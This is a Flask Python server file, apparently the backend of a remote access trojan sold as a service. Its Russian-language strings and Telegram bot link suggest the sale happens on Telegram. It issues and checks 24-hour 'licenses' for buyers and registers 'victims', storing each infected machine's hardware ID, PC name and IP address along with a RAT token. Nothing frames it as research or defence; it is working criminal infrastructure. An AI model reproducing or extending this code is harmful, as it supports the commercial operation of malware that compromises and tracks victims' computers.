from flask import Flask, request, jsonify
import sqlite3
import uuid
import time

app = Flask(__name__)

def init_db():
    conn = sqlite3.connect('database.db')
    c = conn.cursor()
    c.execute('''CREATE TABLE IF NOT EXISTS licenses (
        id TEXT PRIMARY KEY,
        buyer_id INTEGER,
        expires_at INTEGER,
        status TEXT
    )''')
    c.execute('''CREATE TABLE IF NOT EXISTS victims (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        license_id TEXT,
        hardware_id TEXT,
        pc_name TEXT,
        ip TEXT,
        rat_token TEXT,
        first_seen INTEGER
    )''')
    conn.commit()
    conn.close()

init_db()

@app.route('/')
def home():
    return '✅ Сервер работает!'

@app.route('/api/create_license', methods=['GET'])
def create_license():
    license_id = str(uuid.uuid4())[:8]
    expires_at = int(time.time()) + 86400
    
    conn = sqlite3.connect('database.db')
    c = conn.cursor()
    c.execute("INSERT INTO licenses (id, buyer_id, expires_at, status) VALUES (?, ?, ?, ?)",
              (license_id, 7577483159, expires_at, 'active'))
    conn.commit()
    conn.close()
    
    return f"✅ Лицензия: {license_id}\nСсылка: https://t.me/ТВОЙ_БОТ?start={license_id}"

@app.route('/api/check_license', methods=['POST'])
def check_license():
    data = request.json
    license_key = data.get('license_key')
    
    conn = sqlite3.connect('database.db')
    c = conn.cursor()
    c.execute("SELECT * FROM licenses WHERE id=? AND expires_at > ? AND status='active'", 
              (license_key, int(time.time())))
    license = c.fetchone()
    conn.close()
    
    if license:
        return jsonify({'status': 'active'})
    return jsonify({'status': 'invalid'})

@app.route('/api/register_victim', methods=['POST'])
def register_victim():
    data = request.json
    license_key = data.get('license_key')
    hardware_id = data.get('hardware_id')
    pc_name = data.get('pc_name')
    ip = data.get('ip')
    
    conn = sqlite3.connect('database.db')
    c = conn.cursor()
    
    c.execute("SELECT * FROM licenses WHERE id=? AND expires_at > ? AND status='active'", 
              (license_key, int(time.time())))
    license = c.fetchone()
    
    if not license:
        conn.close()
        return jsonify({'status': 'error', 'message': 'Invalid license'})
    
    rat_token = str(uuid.uuid4()).replace('-', '')[:16]
    
    c.execute("INSERT OR REPLACE INTO victims (license_id, hardware_id, pc_name, ip, rat_token, first_seen) VALUES (?,?,?,?,?,?)",
              (license_key, hardware_id, pc_name, ip, rat_token, int(time.time())))
    conn.commit()
    conn.close()
    
    return jsonify({'status': 'success', 'rat_token': rat_token})

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000)
